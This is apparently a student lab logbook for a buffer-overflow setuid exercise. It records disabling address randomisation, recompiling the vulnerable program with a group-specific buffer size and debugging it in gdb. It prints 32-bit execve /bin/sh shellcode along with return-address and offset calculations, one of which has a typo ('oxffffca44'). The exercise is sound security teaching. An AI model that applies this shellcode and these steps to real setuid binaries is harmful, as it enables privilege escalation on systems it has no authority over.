# Logbook 5

## Buffer Overflow Setuid

### Questão 1

Resolver Tasks 1-3 do guião, com Task 2 alterada para refletir o número do grupo

`100+8*3 = 124`

### Task 1

### Task 1: Getting Familiar with Shellcode

Shut off address randomization with
`sudo sysctl -w kernel.randomize_va_space=0`

Changed shell linked to /bin/sh with `sudo ln -sf /bin/zsh /bin/sh`

Compiled the program and ran both 32-bit and 64-bit versions

![1](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/1.png?ref_type=heads)

### Task 2: Understanding the Vulnerable Program

Made an alteration to the `Makefile`, changing L1 from 100 to 124

![2](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/2.png?ref_type=heads)

Compiled program with `make stack-L1` and confirmed the permissions of the resulting program

![3](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/3.png?ref_type=heads)

### Task 3: Launching Attack on 32-bit Program 

Created an empty *badfile* and exectured vulnerable code in debug mode with gdb

![4](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/4.png?ref_type=heads)

![5](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/5.png?ref_type=heads)

![6](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/6.png?ref_type=heads)

![7](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/7.png?ref_type=heads)

![8](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/8.png?ref_type=heads)

Changed the shellcode variable to the 32-bits that executes the shell

>```
>shellcode= (
>  "\x31\xc0"
>  "\x50"
>  "\x68""//sh"
>  "\x68""/bin"
>  "\x89\xe3"
>  "\x50"
>  "\x53"
>  "\x89\xe1"
>  "\x99"
>  "\xb0\x0b"
>  "\xcd\x80"
>).encode('latin-1')

Changed the start variable into

>```
>start = 517 - len(shellcode)
so it would go to the end of the array

Calculated a new return address
>```
>0xffffcac8 + start

Changed the offset
>```
>offset = 0xffffcac8 - oxffffca44 + 4

### Questão 2

A região onde ocorreu o overflow foi calculada na task 3

![8](https://git.fe.up.pt/fsi/fsi2425/logs/l03g03/-/raw/main/assets/LOGBOOK_5_images/8.png?ref_type=heads)